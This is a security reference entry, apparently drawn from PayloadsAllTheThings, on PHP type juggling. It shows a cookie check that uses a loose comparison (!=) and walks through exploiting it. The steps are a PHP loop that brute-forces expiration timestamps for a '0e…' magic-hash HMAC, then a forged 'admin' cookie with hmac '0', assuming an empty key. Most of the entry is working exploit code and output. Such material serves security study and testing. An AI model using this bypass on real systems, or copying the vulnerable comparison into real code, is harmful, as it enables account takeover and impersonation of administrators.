---
id: patt-type-juggling-methodology
name: Type Juggling — Methodology
description: The vulnerability in the following code lies in the use of a loose comparison (!=) to validate the $cookie['hmac'] against the calculated `$hash`.
tags: [web, payloadsallthethings, type-juggling, php-loose-comparison, magic-hash]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Type Juggling/README.md
---

## Methodology

The vulnerability in the following code lies in the use of a loose comparison (!=) to validate the $cookie['hmac'] against the calculated `$hash`.

```php
function validate_cookie($cookie,$key){
 $hash = hash_hmac('md5', $cookie['username'] . '|' . $cookie['expiration'], $key);
 if($cookie['hmac'] != $hash){ // loose comparison
  return false;
  
 }
 else{
  echo "Well done";
 }
}
```

In this case, if an attacker can control the $cookie['hmac'] value and set it to a string like "0", and somehow manipulate the hash_hmac function to return a hash that starts with "0e" followed only by numbers (which is interpreted as zero), the condition $cookie['hmac'] != $hash would evaluate to false, effectively bypassing the HMAC check.

We have control over 3 elements in the cookie:

* `$username` - username you are targeting, probably "admin"
* `$expiration` - a UNIX timestamp, must be in the future
* `$hmac` - the provided hash, "0"

The exploitation phase is the following:

* Prepare a malicious cookie: The attacker prepares a cookie with $username set to the user they wish to impersonate (for example, "admin"), `$expiration` set to a future UNIX timestamp, and $hmac set to "0".
* Brute force the `$expiration` value: The attacker then brute forces different `$expiration` values until the hash_hmac function generates a hash that starts with "0e" and is followed only by numbers. This is a computationally intensive process and might not be feasible depending on the system setup. However, if successful, this step would generate a "zero-like" hash.

 ```php
 // docker run -it --rm -v /tmp/test:/usr/src/myapp -w /usr/src/myapp php:8.3.0alpha1-cli-buster php exp.php
 for($i=1424869663; $i < 1835970773; $i++ ){
  $out = hash_hmac('md5', 'admin|'.$i, '');
  if(str_starts_with($out, '0e' )){
   if($out == 0){
    echo "$i - ".$out;
    break;
   }
  }
 }
 ?>
 ```

* Update the cookie data with the value from the bruteforce: `1539805986 - 0e772967136366835494939987377058`

 ```php
 $cookie = [
  'username' => 'admin',
  'expiration' => 1539805986,
  'hmac' => '0'
 ];
 ```

* In this case we assumed the key was a null string : `$key = '';`
